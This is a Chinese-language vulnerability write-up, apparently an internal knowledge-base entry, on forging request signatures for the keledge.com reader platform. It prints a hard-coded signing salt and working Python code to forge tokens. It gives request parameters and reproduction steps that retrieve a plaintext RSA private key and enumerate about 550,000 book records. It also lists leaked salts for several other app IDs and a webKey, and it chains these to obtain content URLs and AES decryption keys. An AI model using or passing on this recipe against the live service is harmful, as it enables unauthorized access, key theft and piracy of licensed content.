# 可知平台 reader web（AppId=39）签名盐硬编码 → 伪造签名未授权枚举内容/取 RSA 私钥

## 一句话
reader.keledge.com 前端 app.bundle.js 硬编码 reader web 平台（appId=39、BridgePlatformName=kezhi_reader_web）的请求签名盐
`sdfaf&5%$jhkfsda`。验证者无需登录态即可伪造签名调用 gateway.keledge.com/transfer 的
`/rsa/create`（返回 RSA 公私钥、含私钥明文）与 `/content/search`（全库 550721 条图书元数据），
`/aqr/commonauthorize`、`/aqr/authorize` 也接受该签名（进入业务逻辑）。

## 签名算法（照抄，错一点报 Code:13「请求序列号不合法」）
```python
import hashlib
SALT = "sdfaf&5%$jhkfsda"
def token(params):
    # 每个 key 生成 "lowercase(key)/key=value"，按字符串升序排序，
    # 再去掉 "/" 前缀（即按 key 小写升序排列），无分隔符拼接 "k=v"，最后追加盐
    arr = [f"{k.lower()}/{k}={v}" for k, v in params.items()]
    arr.sort()
    s = ''.join(x[x.index('/')+1:] for x in arr) + SALT
    return hashlib.sha1(s.encode()).hexdigest()
```
注：与 api.keledge.com appId=12 的大小写敏感排序（'E'<'a'）不同，此处按 key 小写排序；
与 kezhi_h5(AppId=63) 的 jfdxxx6P(^ds*)afdd*、kezhi_web(AppId=7) 的 OI2W_YeeUw%OHutldsad1xae1、
kezhi_admin(AppId=6) 的 23LKIUHyjn&*(tfs 均不同，勿混用。

## 请求参数集（POST form-urlencoded）
appId=39 & BridgePlatformName=kezhi_reader_web & ApiName=<路径> & apiversion=1.0 & appversion=1.0.0
& timestamp=<utc> & nonce=<rand> & random=<rand> [+ 各接口业务参数] & Token=<sha1>

## 复现
1) POST /transfer/rsa/create → {"Success":true,"Data":{"PublicKeyPemStr":..,"PrivateKeyPemStr":"-----BEGIN RSA PRIVATE KEY-----"}}
2) POST /transfer/content/search（keyword=税法&Cp=1&Ps=2）→ RecordCount=550721，ItemList 含 Title/ExternalId/DefaultFileId/AqrId/AuthorizeUrl/ExtendData/TableOfContentList
3) POST /transfer/aqr/commonauthorize（commonAuthorzieParameters=json）→ Code:22「公共阅读授权解密失败」（签名已通过，进入业务解密）

## 关联
- 该 externalId 可继续喂 api.keledge.com /net/content/GetReadUrl（appId=12，盐 FEyfgrnkQ*!BiwYwY71daq4WQD，kb id=513）换 AuthorToken；
- 再喂 AppId=63 的 /aqr/commonauthorize（盐 jfdxxx6P(^ds*)afdd*，kb id=525）取全量 SplitFileUrls + AES 内容密钥。
- reader 前端另泄露 webKey="!^aRR0881%^f24&%"（config.js）。